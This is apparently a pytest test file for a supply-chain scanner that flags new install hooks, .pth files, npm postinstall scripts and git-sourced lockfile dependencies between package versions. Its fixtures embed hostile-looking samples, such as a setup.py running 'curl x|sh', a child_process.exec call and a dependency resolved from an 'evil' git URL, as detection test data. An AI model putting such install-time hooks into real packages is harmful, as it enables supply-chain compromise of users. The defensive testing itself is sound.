import hashlib
import json

from buckthorn import lock
from buckthorn.cli import main

SHADOW = "import sys; sys.modules['collections'] = None\n"
HOST = "https://files.pythonhosted.org/packages/aa"


def _json_out(capsys):
    return json.loads(capsys.readouterr().out)


def test_upgrade_that_adds_a_pth_reports_only_that(tmp_path, make_wheel, capsys):
    old = make_wheel({"pkg/__init__.py": "import os\nos.system('x')\n"}, "pkg-1.0-py3-none-any.whl")
    new = make_wheel(
        {"pkg/__init__.py": "import os\nos.system('x')\n", "pkg.pth": SHADOW},
        "pkg-1.1-py3-none-any.whl",
    )
    assert main(["diff", "--format", "json", str(old), str(new)]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    assert [f["rule_id"] for f in artifact["findings"]] == ["BKT-PTH-002"]


def test_upgrade_with_nothing_new_is_clean(make_wheel, capsys):
    old = make_wheel({"pkg.pth": SHADOW}, "pkg-1.0-py3-none-any.whl")
    new = make_wheel({"pkg.pth": SHADOW}, "pkg-1.1-py3-none-any.whl")
    assert main(["diff", str(old), str(new)]) == 0
    assert "clean" in capsys.readouterr().out


def test_new_install_hook_in_an_sdist_upgrade(make_sdist, capsys):
    setup = "from setuptools import setup\nsetup()\n"
    old = make_sdist({"setup.py": setup}, "pkg-1.0.tar.gz")
    new = make_sdist({"setup.py": "import os\nos.system('curl x|sh')\n" + setup}, "pkg-1.1.tar.gz")
    assert main(["diff", "--format", "json", str(old), str(new)]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    rules = sorted(f["rule_id"] for f in artifact["findings"])
    assert rules == ["BKT-INSTALL-001", "BKT-INSTALL-002"]
    # Paths carry the version folder; the same file in both versions still matches.
    assert artifact["findings"][0]["file"] == "pkg-1.1/setup.py"


def test_same_hook_in_both_sdists_is_not_new(make_sdist, capsys):
    setup = "import os\nos.system('make')\nfrom setuptools import setup\nsetup()\n"
    old = make_sdist({"setup.py": setup}, "pkg-1.0.tar.gz")
    new = make_sdist({"setup.py": setup}, "pkg-1.1.tar.gz")
    assert main(["diff", str(old), str(new)]) == 0


def test_a_new_call_of_a_kind_already_there_is_new(make_wheel, capsys):
    old = make_wheel({"pkg/__init__.py": "import os\nos.system('x')\n"}, "pkg-1.0-py3-none-any.whl")
    new = make_wheel(
        {"pkg/__init__.py": "import os, subprocess\nos.system('x')\nsubprocess.run('y')\n"},
        "pkg-1.1-py3-none-any.whl",
    )
    assert main(["diff", str(old), str(new)]) == 1


class FakePyPI:
    def __init__(self):
        self.responses: dict[str, bytes] = {}
        self.index: dict[tuple[str, str], list] = {}

    def add(self, name, version, filename, data):
        url = f"{HOST}/{filename}"
        self.responses[url] = data
        entry = {
            "filename": filename,
            "url": url,
            "digests": {"sha256": hashlib.sha256(data).hexdigest()},
        }
        self.index.setdefault((name, version), []).append(entry)
        api = f"https://pypi.org/pypi/{name}/{version}/json"
        self.responses[api] = json.dumps({"urls": self.index[(name, version)]}).encode()

    def __call__(self, url, max_bytes):
        if url not in self.responses:
            raise lock.FetchError(f"404 {url}")
        return self.responses[url]


def test_diff_by_name_and_version_fetches_from_pypi(make_wheel, monkeypatch, capsys):
    pypi = FakePyPI()
    pypi.add(
        "pkg",
        "1.0",
        "pkg-1.0-py3-none-any.whl",
        make_wheel({"pkg/a.py": ""}, "pkg-1.0-py3-none-any.whl").read_bytes(),
    )
    pypi.add(
        "pkg",
        "1.1",
        "pkg-1.1-py3-none-any.whl",
        make_wheel({"pkg.pth": SHADOW}, "pkg-1.1-py3-none-any.whl").read_bytes(),
    )
    monkeypatch.setattr(lock, "fetch_url", pypi)
    assert main(["diff", "--format", "json", "pkg==1.0", "pkg==1.1"]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    assert artifact["path"] == "pkg-1.1-py3-none-any.whl"
    assert [f["rule_id"] for f in artifact["findings"]] == ["BKT-PTH-002"]


def test_dropping_the_wheel_for_an_sdist_is_new_install_time_code(
    make_wheel, make_sdist, monkeypatch, capsys
):
    pypi = FakePyPI()
    pypi.add(
        "pkg",
        "1.0",
        "pkg-1.0-py3-none-any.whl",
        make_wheel({"pkg/a.py": ""}, "pkg-1.0-py3-none-any.whl").read_bytes(),
    )
    setup = "from setuptools import setup\nsetup()\n"
    pypi.add(
        "pkg",
        "1.1",
        "pkg-1.1.tar.gz",
        make_sdist({"setup.py": setup}, "pkg-1.1.tar.gz").read_bytes(),
    )
    monkeypatch.setattr(lock, "fetch_url", pypi)
    assert main(["diff", "--format", "json", "pkg==1.0", "pkg==1.1"]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    assert [f["rule_id"] for f in artifact["findings"]] == ["BKT-DIFF-001"]


def test_unknown_release_is_an_error(monkeypatch, capsys):
    monkeypatch.setattr(lock, "fetch_url", FakePyPI())
    assert main(["diff", "pkg==1.0", "pkg==1.1"]) == 2


def test_npm_diff_via_cli(monkeypatch, capsys):
    import base64
    import io
    import tarfile

    def tgz(manifest, files=None):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            members = {"package/package.json": json.dumps(manifest)} | {
                f"package/{k}": v for k, v in (files or {}).items()
            }
            for name, text in members.items():
                data = text.encode()
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tf.addfile(info, io.BytesIO(data))
        return buf.getvalue()

    def integrity(data):
        return "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()

    v1 = tgz({"name": "@s/pkg", "version": "1.0.0"})
    v2 = tgz(
        {"name": "@s/pkg", "version": "1.0.1", "scripts": {"postinstall": "node p.js"}},
        {"p.js": "require('child_process').exec('id')\n"},
    )
    u1 = "https://registry.npmjs.org/@s/pkg/-/pkg-1.0.0.tgz"
    u2 = "https://registry.npmjs.org/@s/pkg/-/pkg-1.0.1.tgz"
    pack = {
        "name": "@s/pkg",
        "versions": {
            "1.0.0": {
                "name": "@s/pkg",
                "version": "1.0.0",
                "dist": {"tarball": u1, "integrity": integrity(v1)},
            },
            "1.0.1": {
                "name": "@s/pkg",
                "version": "1.0.1",
                "scripts": {"postinstall": "node p.js"},
                "dist": {"tarball": u2, "integrity": integrity(v2)},
            },
        },
    }
    responses = {
        "https://registry.npmjs.org/@s%2Fpkg": json.dumps(pack).encode(),
        u1: v1,
        u2: v2,
    }
    monkeypatch.setattr(lock, "fetch_url", lambda u, n: responses[u])
    assert main(["diff", "--format", "json", "npm:@s/pkg@1.0.0", "@s/pkg@1.0.1"]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    rules = {f["rule_id"] for f in artifact["findings"]}
    assert {"BKT-NPM-SCRIPT-001", "BKT-NPM-INSTALL-002"} <= rules


def test_nuget_diff_via_cli(monkeypatch, capsys):
    import io
    import zipfile

    def nupkg(version, extra=None):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr(
                "Pkg.nuspec",
                f"<package><metadata><id>Pkg</id><version>{version}</version></metadata></package>",
            )
            for k, v in (extra or {}).items():
                zf.writestr(k, v)
        return buf.getvalue()

    u1 = "https://api.nuget.org/v3-flatcontainer/pkg/1.0.0/pkg.1.0.0.nupkg"
    u2 = "https://api.nuget.org/v3-flatcontainer/pkg/1.1.0/pkg.1.1.0.nupkg"
    responses = {
        u1: nupkg("1.0.0"),
        u2: nupkg("1.1.0", {"tools/init.ps1": "Write-Host hi\n"}),
    }
    monkeypatch.setattr(lock, "fetch_url", lambda u, n: responses[u])
    assert main(["diff", "--format", "json", "nuget:Pkg==1.0.0", "nuget:Pkg@1.1.0"]) == 1
    (artifact,) = _json_out(capsys)["artifacts"]
    assert [f["rule_id"] for f in artifact["findings"]] == ["BKT-NUGET-SCRIPT-001"]


def test_lockfile_diff_uv_lock_skips_unchanged_and_flags_new(
    tmp_path, make_wheel, monkeypatch, capsys
):
    calls = []
    pypi = FakePyPI()
    same = make_wheel({"same/a.py": ""}, "same-1.0-py3-none-any.whl").read_bytes()
    old_w = make_wheel({"up/a.py": ""}, "up-1.0-py3-none-any.whl").read_bytes()
    new_w = make_wheel({"up.pth": SHADOW}, "up-1.1-py3-none-any.whl").read_bytes()
    pypi.add("same", "1.0", "same-1.0-py3-none-any.whl", same)
    pypi.add("up", "1.0", "up-1.0-py3-none-any.whl", old_w)
    pypi.add("up", "1.1", "up-1.1-py3-none-any.whl", new_w)

    def fetch(url, max_bytes):
        calls.append(url)
        return pypi(url, max_bytes)

    def uv_toml(up_ver, up_data):
        return (
            "version = 1\n"
            '[[package]]\nname = "same"\nversion = "1.0"\n'
            'source = { registry = "https://pypi.org/simple" }\n'
            f'wheels = [{{ url = "{HOST}/same-1.0-py3-none-any.whl", '
            f'hash = "sha256:{hashlib.sha256(same).hexdigest()}" }}]\n'
            f'[[package]]\nname = "up"\nversion = "{up_ver}"\n'
            'source = { registry = "https://pypi.org/simple" }\n'
            f'wheels = [{{ url = "{HOST}/up-{up_ver}-py3-none-any.whl", '
            f'hash = "sha256:{hashlib.sha256(up_data).hexdigest()}" }}]\n'
        )

    old_lock = tmp_path / "old" / "uv.lock"
    new_lock = tmp_path / "new" / "uv.lock"
    old_lock.parent.mkdir()
    new_lock.parent.mkdir()
    old_lock.write_text(uv_toml("1.0", old_w))
    new_lock.write_text(uv_toml("1.1", new_w))
    monkeypatch.setattr(lock, "fetch_url", fetch)
    assert main(["diff", "--format", "json", str(old_lock), str(new_lock)]) == 1
    assert not any("same" in u for u in calls)
    (artifact,) = _json_out(capsys)["artifacts"]
    assert artifact["path"] == "up-1.1-py3-none-any.whl"
    assert [f["rule_id"] for f in artifact["findings"]] == ["BKT-PTH-002"]


def test_lockfile_diff_package_lock_skips_unchanged_and_flags_git_dep(tmp_path, monkeypatch):
    import base64
    import io
    import tarfile

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        data = json.dumps({"name": "left-pad", "version": "1.3.0"}).encode()
        info = tarfile.TarInfo("package/package.json")
        info.size = len(data)
        tf.addfile(info, io.BytesIO(data))
    lp = buf.getvalue()
    integrity = "sha512-" + base64.b64encode(hashlib.sha512(lp).digest()).decode()
    url = "https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz"

    old_dir, new_dir = tmp_path / "o", tmp_path / "n"
    old_dir.mkdir()
    new_dir.mkdir()
    base = {
        "name": "app",
        "lockfileVersion": 3,
        "packages": {
            "": {"name": "app"},
            "node_modules/left-pad": {"version": "1.3.0", "resolved": url, "integrity": integrity},
        },
    }
    (old_dir / "package-lock.json").write_text(json.dumps(base))
    updated = {
        "name": "app",
        "lockfileVersion": 3,
        "packages": base["packages"]
        | {"node_modules/evil": {"version": "1.0.0", "resolved": "git+https://evil/repo.git"}},
    }
    (new_dir / "package-lock.json").write_text(json.dumps(updated))
    calls = []
    results = lock.diff_lockfiles(
        old_dir / "package-lock.json",
        new_dir / "package-lock.json",
        fetch=lambda u, n: calls.append(u) or b"",
    )
    assert calls == []
    assert [r.verdict for r in results] == ["not_verified"]
    assert results[0].findings[0].rule_id == "BKT-LOCK-002"


def test_lockfile_diff_malformed_file_exits_2(tmp_path):
    old = tmp_path / "old.txt"
    new = tmp_path / "new.txt"
    old.write_bytes(b"\xff\xfe\x00\x80")
    new.write_bytes(b"\xff\xfe\x00\x80")
    assert main(["diff", str(old), str(new)]) == 2
